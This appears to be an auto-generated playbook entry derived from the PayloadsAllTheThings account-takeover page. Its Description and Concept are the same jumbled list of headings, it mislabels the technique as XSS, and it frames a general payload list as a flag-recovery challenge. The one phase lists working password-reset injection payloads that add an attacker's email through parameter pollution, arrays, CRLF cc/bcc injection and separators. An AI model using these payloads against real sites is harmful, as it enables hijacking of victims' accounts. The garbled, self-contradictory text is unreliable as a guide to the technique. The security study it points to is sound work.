# Account Takeover

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8CCCCD872EEB7778`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Account Takeover/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Account%20Takeover/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Password Reset Feature Password Reset Token Leak via Referrer Account Takeover Through Password Reset Poisoning Password Reset via Email Parameter IDOR on API Parameters Weak Password Reset Token Leaking Password Reset Token Password Reset via Username Collision Account Takeover Due To Unicode Normalization Issue Account Takeover via Web Vulnerabilities Account Takeover via Cross Site Scripting Account Takeover via HTTP Request Smuggling Account Takeover via CSRF References

## Concept

Password Reset Feature Password Reset Token Leak via Referrer Account Takeover Through Password Reset Poisoning Password Reset via Email Parameter IDOR on API Parameters Weak Password Reset Token Leaking Password Reset Token Password Reset via Username Collision Account Takeover Due To Unicode Normalization Issue Account Takeover via Web Vulnerabilities Account Takeover via Cross Site Scripting Account Takeover via HTTP Request Smuggling Account Takeover via CSRF References

## Objective

Reproduce the documented solution for Account Takeover and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Password Reset via Email Parameter

## Tools

burpsuite, python, git

## Phases

### analysis: Password Reset via Email Parameter

Perform the documented Password Reset via Email Parameter step.

**Expected:** # parameter pollution
email=victim@mail.com&email=hacker@mail.com

# array of emails
{"email":["victim@mail.com","hacker@mail.com"]}

# carbon copy
email=victim@mail.com%0A%0Dcc:hacker@mail.com
email=victim@mail.com%0A%0Dbcc:hacker@mail.com

# separator
email=victim@mail.com,hacker@mail.com
email=victim@mail.com%20hacker@mail.com
email=victim@mail.com|hacker@mail.com

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Account Takeover/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Account%20Takeover/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
